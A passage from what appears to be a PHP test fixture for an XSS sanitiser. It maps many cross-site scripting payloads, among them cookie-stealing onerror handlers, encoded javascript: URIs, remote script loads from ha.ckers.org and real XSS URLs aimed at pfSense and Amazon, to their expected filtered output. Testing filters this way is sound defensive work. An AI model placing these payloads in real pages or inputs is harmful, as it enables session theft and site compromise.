            '<a onerror=`alert(document.cookie)`>xxs</a>'                                                                                                                                                                               => '<a >xxs</a>',
            '<a href=http://foo.bar STYLE=xss:expression(alert("XSS"))>xxs style</a>'                                                                                                                                                   => '<a >xxs style</a>',
            '<SCRIPT>alert(\'XSS\');</SCRIPT>'                                                                                                                                                                                          => '',
            '\'\';!--"<XSS onclick="alert">=&{()}'                                                                                                                                                                                      => '\'\';!--"<XSS >=&{()}',
            '<SCRIPT SRC=http://ha.ckers.org/xss.js></SCRIPT>'                                                                                                                                                                          => '',
            '<IMG SRC="javascript:alert(\'XSS\');">'                                                                                                                                                                                    => '<IMG SRC="">',
            '<IMG SRC=javascript:alert(\'XSS\')>'                                                                                                                                                                                       => '<IMG >',
            '<IMG SRC=JaVaScRiPt:alert(\'XSS\')>'                                                                                                                                                                                       => '<IMG >',
            '<IMG SRC=javascript:alert(&quot;XSS&quot;)>'                                                                                                                                                                               => '<IMG SRC="">',
            '<IMG SRC=`javascript:alert("RSnake says, \'XSS\'")`>'                                                                                                                                                                      => '<IMG >',
            '<IMG SRC=javascript:alert(String.fromCharCode(88,83,83))>'                                                                                                                                                                 => '<IMG >',
            'SRC=&#10<IMG 6;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>'                                                                                  => 'SRC=&#10;<IMG 6;avascript:alert&#40;\'XSS\'&#41;>',
            '<IMG SRC=&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041>' => '<IMG SRC="">',
            '<IMG SRC=&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29>'                                                                                             => '<IMG SRC="">',
            '<IMG SRC="jav	ascript:alert(\'XSS\');">'                                                                                                                                                                                   => '<IMG SRC="">',
            '<IMG SRC="jav&#x09;ascript:alert(\'XSS\');">'                                                                                                                                                                              => '<IMG SRC="">',
            '<IMG SRC="jav&#x0A;ascript:alert(\'XSS\');">'                                                                                                                                                                              => '<IMG SRC="">',
            '<IMG SRC=" &#14;  javascript:alert(\'XSS\');">'                                                                                                                                                                            => '<IMG SRC="">',
            '<IMG%0aSRC%0a=%0a"%0aj%0aa%0av%0aa%0as%0ac%0ar%0ai%0ap%0at%0a:%0aa%0al%0ae%0ar%0at%0a(%0a\'%0aX%0aS%0aS%0a\'%0a)%0a"%0a>'                                                                                                  => "<IMG\nsrc\n=\n\"\"\n>",
            '<IMG SRC=java%00script:alert(\"XSS\")>'                                                                                                                                                                                    => '<IMG >',
            '<SCR%00IPT>alert(\"XSS\")</SCR%00IPT>'                                                                                                                                                                                     => '',
            '<SCRIPT/XSS SRC="http://ha.ckers.org/xss.js"></SCRIPT>'                                                                                                                                                                    => '',
            '<SCRIPT SRC=http://ha.ckers.org/xss.js?<B>'                                                                                                                                                                                => '',
            '<IMG SRC="javascript:alert(\'XSS\')"'                                                                                                                                                                                      => '&lt;IMG src=""',
            '<SCRIPT>a=/XSS/'                                                                                                                                                                                                           => '',
            '\";alert(\'XSS\');//'                                                                                                                                                                                                      => '\";alert&#40;\'XSS\'&#41;;//',
            '<INPUT TYPE="IMAGE" SRC="javascript:alert(\'XSS\');">'                                                                                                                                                                     => '&lt;INPUT TYPE="IMAGE" SRC=""&gt;',
            '<BODY BACKGROUND="javascript:alert(\'XSS\')">'                                                                                                                                                                             => '&lt;BODY BACKGROUND="(\'XSS\')"&gt;',
            '<BODY ONLOAD=alert(\'XSS\')>'                                                                                                                                                                                              => '&lt;BODY &gt;',
            '<IMG DYNSRC="javascript:alert(\'XSS\')">'                                                                                                                                                                                  => '<IMG DYNSRC="(\'XSS\')">',
            '<IMG LOWSRC="javascript:alert(\'XSS\')">'                                                                                                                                                                                  => '<IMG LOWSRC="(\'XSS\')">',
            '<BGSOUND SRC="javascript:alert(\'XSS\');">'                                                                                                                                                                                => '<IMG >',
            '<DIV STYLE="width:' . "\n" . 'expression(alert(\'XSS\'));">'                                                                                                                                                               => '<DIV >',
            '<LAYER SRC="http://ha.ckers.org/scriptlet.html"></LAYER>'                                                                                                                                                                  => '&lt;LAYER SRC="http://ha.ckers.org/scriptlet.html"&gt;&lt;/LAYER&gt;',
            '<LINK REL="stylesheet" HREF="javascript:alert(\'XSS\');">'                                                                                                                                                                 => '&lt;LINK REL="stylesheet" HREF="http://ha.ckers.org/xss.css"&gt;',
            '<LINK REL="stylesheet" HREF="http://ha.ckers.org/xss.css">'                                                                                                                                                                => '&lt;LINK REL="stylesheet" HREF="http://ha.ckers.org/xss.css"&gt;',
            '<link rel=stylesheet href=data:,*%7bx:expression(write(1))%7d'                                                                                                                                                             => '&lt;link rel=stylesheet href=data:,*{x:write(1))}',
            '<STYLE>@import\'http://ha.ckers.org/xss.css\';</STYLE>'                                                                                                                                                                    => '&lt;STYLE&gt;@import\'http://ha.ckers.org/xss.css\';&lt;/STYLE&gt;',
            '<style>p[foo=bar{}*{-o-link:\'javascript:alert(1)\'}{}*{-o-link-source:current}*{background:red}]{background:green};</style>'                                                                                              => '&lt;style&gt;p[foo=bar{}*{-o-link:\'(1)\'}{}*{-o-link-source:current}*{background:red}]{background:green};&lt;/style&gt;',
            '<DIV STYLE="width: expression(alert(\'XSS\'));">lall</div>'                                                                                                                                                                => '<DIV >lall</div>',
            '<DIV STYLE=\'width: expression(alert("XSS"));\'>lall</div>'                                                                                                                                                                => '<DIV >lall</div>',
            '<DIV STYLE="width: expression(alert(\'XSS\'));" title="lall" STYLE=\'width: expression(alert("XSS"));\'>lall</div>'                                                                                                        => '<DIV  title="lall" >lall</div>',
            '<META HTTP-EQUIV="Link" Content="<http://ha.ckers.org/xss.css>; REL=stylesheet">'                                                                                                                                          => '&lt;META HTTP-EQUIV="Link" Content="<http://ha.ckers.org/xss.css>; REL=stylesheet">',
            '<STYLE>BODY{-moz-binding:url("http://ha.ckers.org/xssmoz.xml#xss")}</STYLE>'                                                                                                                                               => '&lt;STYLE&gt;BODY{:url("http://ha.ckers.org/xssmoz.xml#xss")}&lt;/STYLE&gt;',
            '<IMG SRC=\'vbscript:msgbox("XSS")\'>'                                                                                                                                                                                      => '<IMG SRC=\'\'>',
            '<IMG SRC="mocha:[code]">'                                                                                                                                                                                                  => '<IMG SRC="">',
            '<IMG SRC="livescript:[code]">'                                                                                                                                                                                             => '<IMG SRC="">',
            '<META HTTP-EQUIV="refresh" CONTENT="0;url=javascript:alert(\'XSS\');">'                                                                                                                                                    => '&lt;META HTTP-EQUIV="refresh" CONTENT="0;url=PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K"&gt;',
            '<META HTTP-EQUIV="refresh" CONTENT="0;url=data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K">'                                                                                                                => '&lt;META HTTP-EQUIV="refresh" CONTENT="0;url=PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K"&gt;',
            '<META HTTP-EQUIV="Link" Content="<javascript:alert(\'XSS\')>; REL=stylesheet">'                                                                                                                                            => '&lt;META HTTP-EQUIV="Link" Content="&lt;(\'XSS\')&gt;; REL=stylesheet"&gt;',
            '<META HTTP-EQUIV="refresh" CONTENT="0; URL=http://;URL=javascript:alert(\'XSS\');">'                                                                                                                                       => '&lt;META HTTP-EQUIV="refresh" CONTENT="0; URL=http://;URL=(\'XSS\');"&gt;',
            '<a><a><p></a></p><meta property="the:property" content="No results for;url=hxxp://www.maliciousxss.com" HTTP-EQUIV="refresh" blah=" (Page 1)" />foobar</a>'                                                                => '<a><a><p></a></p>&lt;meta property="the:property" content="No results for;url=hxxp://www.maliciousxss.com" HTTP-EQUIV="refresh" blah=" (Page 1)" /&gt;foobar</a>',
            '<IFRAME SRC="javascript:alert(\'XSS\');"></IFRAME>'                                                                                                                                                                        => '&lt;FRAMESET&gt;&lt;FRAME SRC=""&gt;&lt;/FRAMESET&gt;',
            '<FRAMESET><FRAME SRC="javascript:alert(\'XSS\');"></FRAMESET>'                                                                                                                                                             => '&lt;FRAMESET&gt;&lt;FRAME SRC=""&gt;&lt;/FRAMESET&gt;',
            '<TABLE BACKGROUND="javascript:alert(\'XSS\')">'                                                                                                                                                                            => '<TABLE BACKGROUND="(\'XSS\')">',
            '<DIV STYLE="background-image: url(javascript:alert(\'XSS\'))">'                                                                                                                                                            => '<DIV >',
            '<DIV STYLE="width: expression(alert(\'XSS\'));">'                                                                                                                                                                          => '<DIV >',
            '<STYLE>@im\port\'\ja\vasc\ript:alert("XSS")\';</STYLE>'                                                                                                                                                                    => '&lt;STYLE&gt;@im\port\'\ja\vasc\ript:alert&#40;"XSS"&#41;\';&lt;/STYLE&gt;',
            '<IMG STYLE="xss:expr/*XSS*/ession(alert(\'XSS\'))">'                                                                                                                                                                       => '<IMG >',
            '<XSS STYLE="xss:expression(alert(\'XSS\'))">'                                                                                                                                                                              => '<XSS >',
            'exp/*<XSS STYLE=\'no\xss:noxss("*//*");>'                                                                                                                                                                                  => 'exp/*<XSS >',
            '<STYLE TYPE="text/javascript">alert(\'XSS\');</STYLE>'                                                                                                                                                                     => '&lt;STYLE TYPE="text/javascript"&gt;alert&#40;\'XSS\'&#41;;&lt;/STYLE&gt;',
            '<STYLE>.XSS{background-image:url("javascript:alert(\'XSS\')");}</STYLE><A CLASS=XSS></A>'                                                                                                                                  => '&lt;STYLE TYPE="text/javascript"&gt;alert&#40;\'XSS\'&#41;;&lt;/STYLE&gt;',
            '<STYLE type="text/css">BODY{background:url("javascript:alert(\'XSS\')")}</STYLE>'                                                                                                                                          => '&lt;STYLE type="text/css"&gt;BODY{background:url("(\'XSS\')")}&lt;/STYLE&gt;',
            '<BASE HREF="javascript:alert(\'XSS\');//">'                                                                                                                                                                                => '&lt;BASE HREF=""&gt;',
            '<object allowscriptaccess="always" data="test.swf"></object>'                                                                                                                                                              => '&lt;object allowscriptaccess="always" data="test.swf"&gt;&lt;/object&gt;',
            '<OBJECT TYPE="text/x-scriptlet" DATA="http://ha.ckers.org/scriptlet.html"></OBJECT>'                                                                                                                                       => '&lt;OBJECT TYPE="text/x-scriptlet" DATA="http://ha.ckers.org/scriptlet.html"&gt;&lt;/OBJECT&gt;',
            '<OBJECT classid=clsid:ae24fdae-03c6-11d1-8b76-0080c744f389><param name=url value=javascript:alert(\'XSS\')></OBJECT>'                                                                                                      => '&lt;OBJECT classid=clsid:ae24fdae-03c6-11d1-8b76-0080c744f389&gt;<param name=url value=(\'XSS\')>&lt;/OBJECT&gt;',
            'getURL("javascript:alert(\'XSS\')")'                                                                                                                                                                                       => 'getURL("(\'XSS\')")',
            '<EMBED SRC="http://ha.ckers.Using an EMBED tag you can embed a Flash movie that contains XSS. Click here for a demo. If you add the attributes allowScriptAccess="never" and allownetworking="internal" it can mitigate this risk (thank you to Jonathan Vanasco for the info).:
org/xss.swf" AllowScriptAccess="always"></EMBED>' => '&lt;EMBED SRC="http://ha.ckers.Using an EMBED tag you can embed a Flash movie that contains XSS. Click here for a demo. If you add the attributes allowScriptAccess="never" and allownetworking="internal" it can mitigate this risk (thank you to Jonathan Vanasco for the info).:
org/xss.swf" AllowScriptAccess="always"&gt;&lt;/EMBED&gt;',
            '<EMBED SRC="data:image/svg+xml;base64,PHN2ZyB4bWxuczpzdmc9Imh0dH A6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiB4bWxucz0iaHR0cDovL3d3dy53My5vcmcv MjAwMC9zdmciIHhtbG5zOnhsaW5rPSJodHRwOi8vd3d3LnczLm9yZy8xOTk5L3hs aW5rIiB2ZXJzaW9uPSIxLjAiIHg9IjAiIHk9IjAiIHdpZHRoPSIxOTQiIGhlaWdodD0iMjAw IiBpZD0ieHNzIj48c2NyaXB0IHR5cGU9InRleHQvZWNtYXNjcmlwdCI+YWxlcnQoIlh TUyIpOzwvc2NyaXB0Pjwvc3ZnPg==" type="image/svg+xml" AllowScriptAccess="always"></EMBED>' => '&lt;EMBED SRC="" type="image/svg+xml" AllowScriptAccess="always"&gt;&lt;/EMBED&gt;',
            '<!--<value><![CDATA[<XML ID=I><X><C><![CDATA[<IMG SRC="javas<![CDATA[cript:alert(\'XSS\');">'                                                                                                                                                                                                                                                                                                                                              => '&lt;!--<value>&lt;![CDATA[&lt;XML ID=I&gt;<X><C>&lt;![CDATA[<IMG SRC="">',
            '<XML SRC="http://ha.ckers.org/xsstest.xml" ID=I></XML>'                                                                                                                                                                                                                                                                                                                                                                                    => '&lt;XML SRC="http://ha.ckers.org/xsstest.xml" ID=I&gt;&lt;/XML&gt;',
            '<XML ID="xss"><I><B><IMG SRC="javas<!-- -->cript:alert(\'XSS\')"></B></I></XML>'                                                                                                                                                                                                                                                                                                                                                           => '&lt;XML ID="xss"&gt;<I><B><IMG SRC=""></B></I>&lt;/XML&gt;',
            '<HTML><BODY>'                                                                                                                                                                                                                                                                                                                                                                                                                              => '&lt;HTML&gt;&lt;BODY&gt;',
            '<SCRIPT SRC="http://ha.ckers.org/xss.jpg"></SCRIPT>'                                                                                                                                                                                                                                                                                                                                                                                       => '',
            '<!--#exec cmd="/bin/echo \'<SCRIPT SRC\'"--><!--#exec cmd="/bin/echo \'=http://ha.ckers.org/xss.js></SCRIPT>\'"-->'                                                                                                                                                                                                                                                                                                                        => '&lt;!--#exec cmd="/bin/echo \'&lt;!--#exec cmd="/bin/echo \'=http://ha.ckers.org/xss.js>\'"--&gt;',
            '<? echo(\'<SCR)\';'                                                                                                                                                                                                                                                                                                                                                                                                                        => '&lt;? echo(\'&lt;SCR)\';',
            '<META HTTP-EQUIV="Set-Cookie" Content="USERID=&lt;SCRIPT&gt;alert(\'XSS\')&lt;/SCRIPT&gt;">'                                                                                                                                                                                                                                                                                                                                               => '&lt;META HTTP-EQUIV="Set-Cookie" Content="USERID="&gt;',
            '<HEAD><META HTTP-EQUIV="CONTENT-TYPE" CONTENT="text/html; charset=UTF-7"> </HEAD>+ADw-SCRIPT+AD4-alert(\'XSS\');+ADw-/SCRIPT+AD4-'                                                                                                                                                                                                                                                                                                         => '&lt;HEAD&gt;&lt;META HTTP-EQUIV="CONTENT-TYPE" CONTENT="text/html; charset=UTF-7"&gt; &lt;/HEAD&gt;', // UTF-7
            '<img src="http://test.de/[0xE0]">
      ... foo ...
      ... bar ...
      " onerror="alert(\'XSS\')"
      <div>lall</div>' => '<img src="http://test.de/[0xE0]">
      ... foo ...
      ... bar ...
      " ="alert&#40;\'XSS\'&#41;"
      <div>lall</div>',
            '<script>+-+-1-+-+alert(1)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => '',
            '<body/onload=&lt;!--&gt;&#10alert(1)>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '&lt;body/&gt;',
            '<a aa aaa aaaa aaaaa aaaaaa aaaaaaa aaaaaaaa  aaaaaaaaa aaaaaaaaaa  href=j&#97v&#97script&#x3A;&#97lert(1)>ClickMe'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => '<a >ClickMe',
            '<--`<img/src=` onerror=alert(1)> --!>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '&lt;--`&lt;img/&gt; --!&gt;',
            '<script/src=&#100&#97&#116&#97:text/&#x6a&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x000070&#x074,&#x0061;&#x06c;&#x0065;&#x00000099;&#x00074;(1)></script> ​'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      => '  ',
            '<meta charset="x-imap4-modified-utf7">&<script&S1&TS&1>alert&A7&(1)&R&UA;&&<&A9&11/script&X&>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                => '&lt;meta charset="x-imap4-modified-utf7"&gt;&alert&A7&(1)&R&UA;&&&lt;&A9&11/script&X&&gt;',
            '<div id=”3″><meta charset=”x-imap4-modified-utf7″>&<script&S1&TS&1>alert&A7&(1)&R&UA;&&<&A9&11/script&X&>//[“‘`–>]]>]</div>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => '<div id="”3″">&lt;meta charset="”x-imap4-modified-utf7″"&gt;&alert&A7&(1)&R&UA;&&&lt;&A9&11/script&X&&gt;//[“‘`–&gt;]]&gt;]&lt;/div&gt;',
            '<SCRIPT a=">" SRC="http://ha.ckers.org/xss.js"></SCRIPT>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => '" >',
            '<SCRIPT a=">" \'\' SRC="http://ha.ckers.org/xss.js"></SCRIPT>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                => '" \'\' >',
            '<SCRIPT "a=\'>\'" SRC="http://ha.ckers.org/xss.js"></SCRIPT>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 => '\'" >',
            '<SCRIPT a=`>` SRC="http://ha.ckers.org/xss.js"></SCRIPT>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => '` >',
            'onAttribute="bar"'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            => '="bar"',
            "onAttribute=\"<script>alert('bar')</script>\""                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                => '=""',
            "<BGSOUND SRC=\"javascript:alert('XSS');\">"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   => '&lt;BGSOUND SRC=""&gt;', // BGSOUND
            "<LINK REL=\"stylesheet\" HREF=\"javascript:alert('XSS');\">"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => '&lt;LINK REL="stylesheet" HREF=""&gt;', // STYLE sheet
            '<STYLE>BODY{-moz-binding:url("http://ha.ckers.org/xssmoz.xml#xss")}</styel>foo'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '&lt;STYLE&gt;BODY{:url("http://ha.ckers.org/xssmoz.xml#xss")}</styel>foo', // Remote style sheet
            "<STYLE>@im\\port'\\jaasc\ript:alert(\"XSS\")';</STYLE>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       => "&lt;STYLE&gt;@im\port'\jaasc\ript:alert&#40;\"XSS\"&#41;';&lt;/STYLE&gt;", // STYLE tags with broken up JavaScript for XSS
            "<XSS STYLE=\"xss:expression_r(alert('XSS'))\">"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '<XSS >', // Anonymous HTML with STYLE attribute
            '<XSS STYLE="behavior: url(xss.htc);">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '<XSS >', // Local htc file
            '¼script¾alert(¢XSS¢)¼/script¾'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                => '', // US-ASCII encoding
            "<IMG defang_SRC=javascript:alert\(&quot;XSS&quot;\)>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         => '<IMG defang_SRC="\(&quot;XSS&quot;\)">', // IMG
            '<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => '<IMG SRC="">',
            '<img src =x onerror=confirm(document.cookie);>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '<img >',
            "<IMG SRC=\"jav	ascript:alert('XSS');\">"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      => '<IMG SRC="">',
            "<IMG SRC=\"jav&#x09;ascript:alert('XSS');\">"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 => '<IMG SRC="">',
            "<IMG SRC=\"jav&#x09;ascript:alert&rpar;'XSS'&rpar;;\">"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       => '<IMG SRC="">',
            "<IMG SRC=\"jav&#x0A;ascript:alert('XSS');\">"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 => '<IMG SRC="">',
            '<test lall=&amp;amp;#039;jav&#x0A;ascript:alert(\\&amp;amp;#039;XSS\\&amp;amp;#039;);&amp;amp;#039;>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         => '<test lall="&#039;(\\&#039;XSS\\&#039;);&#039;">',
            "<IMG SRC\n=\n\"\nj\na\nv\n&#x0A;a\ns\nc\nr\ni\np\nt\n:\na\nl\ne\nr\nt\n(\n'\nX\nS\nS\n'\n)\n;\">"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             => "<IMG SRC\n=\n\"\">",
            "<IMG SRC=java�script:alert('XSS')>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => '<IMG >',
            "<DIV STYLE=\"background-image:\\0075\\0072\\006C\\0028'\\006a\\0061\\0076\\0061\\0073\\0063\\0072\\0069\\0070\\0074\\003a\\0061\\006c\\0065\\0072\\0074\\0028\\0027\\0058\\0053\\0053\\0027\\0029'\\0029\">"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => '<DIV >',
            "<STYLE>.XSS{background-image:url(\"javascript:alert('XSS')\");}</STYLE><A CLASS=XSS></A>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => '&lt;STYLE&gt;.XSS{background-image:url("(\'XSS\')");}&lt;/STYLE&gt;<A CLASS=XSS></A>',
            "<META HTTP-EQUIV=\"refresh\" CONTENT=\"0;url=javascript:alert('XSS');\">"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => '&lt;META HTTP-EQUIV="refresh" CONTENT="0;url=(\'XSS\');"&gt;', // META
            "<IFRAME SRC=\"javascript:alert('XSS');\"></IFRAME>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => '&lt;IFRAME SRC=""&gt;&lt;/IFRAME&gt;', // IFRAME
            '<applet code=A21 width=256 height=256 archive="toir.jar"></applet>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => '&lt;applet code=A21 width=256 height=256 archive="toir.jar"&gt;&lt;/applet&gt;',
            '<applet code="javascript:confirm(document.cookie);">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         => '&lt;applet code="();"&gt;',
            '<script Language="JavaScript" event="FSCommand (command, args)" for="theMovie">...</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => '...', // <script>
            '<SCRIPT>document.write("<SCRI");</SCRIPT>PT SRC="http://ha.ckers.org/xss.js"></SCRIPT>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       => 'PT >', // XSS using HTML quote encapsulation
            '<SCR�IPT>alert("XSS")</SCR�IPT>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              => '',
            "Би шил идэй чадна,<STYLE>li {list-style-image: url(\"javascript:alert('XSS')\");}</STYLE><UL><LI>我能吞下玻璃而不傷身體</br>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            => 'Би шил идэй чадна,&lt;STYLE&gt;li {list-style-image: url("(\'XSS\')");}&lt;/STYLE&gt;<UL><LI>我能吞下玻璃而不傷身體</br>',
            "';alert(String.fromCharCode(88,83,83))//';alert(String.fromCharCode(88,83,83))//\"\; alert(String.fromCharCode(88,83,83))//\"\;alert(String.fromCharCode(88,83,83))//--></SCRIPT>\">'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => '\';alert&#40;String.fromCharCode(88,83,83&#41;)//\';alert&#40;String.fromCharCode(88,83,83&#41;)//"\; alert&#40;String.fromCharCode(88,83,83&#41;)//"\;alert&#40;String.fromCharCode(88,83,83&#41;)//-->">\'>',
            'म काँच खान सक्छू र मलाई केहि नी हुन्‍न् <IMG SRC=javascript:alert(String.fromCharCode(88,83,83))>।'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => 'म काँच खान सक्छू र मलाई केहि नी हुन्न् <IMG >।',
            "https://[host]/testing?foo=bar&tab=<script>alert('foobar')</script>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          => 'https://[host]/testing?foo=bar&tab=',
            'https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_qty=%27%22%3E%3Cscript%3Ealert%28%27ImmuniWeb%27%29;%3C/script%3E'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              => "https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_qty='\">", // XSS to attack "pfSense" - https://www.htbridge.com/advisory/HTB23251
            'https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_protocolflags=%27%22%3E%3Cscript%3Ealert%28%27ImmuniWeb%27%29;%3C/script%3E'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    => "https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_protocolflags='\">",
            'https://[host]/diag_logs_filter.php?filterlogentries_submit=1&filterlogentries_s ourceport=%27%22%3E%3Cscript%3Ealert%28%27ImmuniWeb%27%29;%3C/script%3E'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => "https://[host]/diag_logs_filter.php?filterlogentries_submit=1&filterlogentries_s ourceport='\">",
            'https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_destinationport=%27%22%3E%3Cscript%3Ealert%28%27ImmuniWeb%27%29;%3C/script%3E'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => "https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_destinationport='\">",
            'https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_destinationipaddress=%27%22%3E%3Cscript%3Ealert%28%27ImmuniWeb%27%29;%3C/script%3 E'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            => "https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_destinationipaddress='\">",
            'https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_sourceport=%27%22%3E%3Cscript%3Ealert%28%27ImmuniWeb%27%29;%3C/script%3E'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       => "https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_sourceport='\">",
            'https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_sourceipaddress=%27%22%3E%3Cscript%3Ealert%28%27ImmuniWeb%27%29;%3C/script%3E'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => "https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_sourceipaddress='\">",
            'https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_time=%27%22%3E%3Cscript%3Ealert%28%27ImmuniWeb%27%29;%3C/script%3E'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             => "https://[host]/diag_logs_filter.phpfilterlogentries_submit=1&filterlogentries_time='\">",
            "http://www.amazon.com/review/R3FSGZJ3NBYZM/?id=brute'-alert('XSSPOSED' )-'logic"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              => "http://www.amazon.com/review/R3FSGZJ3NBYZM/?id=brute'-alert&#40;'XSSPOSED' &#41;-'logic", // XSS from amazon -> https://www.xssposed.org/search/?search=amazon.com&type=host&
            "User-Agent: </script><svg/onload=alert('xssposed')>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          => 'User-Agent: &lt;svg/&gt;',
            "https://www.amazon.com/gp/aw/ya/181-1583093-7256013/\"></form><script>a lert('Lohit Tummalapenta')</script>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => 'https://www.amazon.com/gp/aw/ya/181-1583093-7256013/">&lt;/form&gt;',
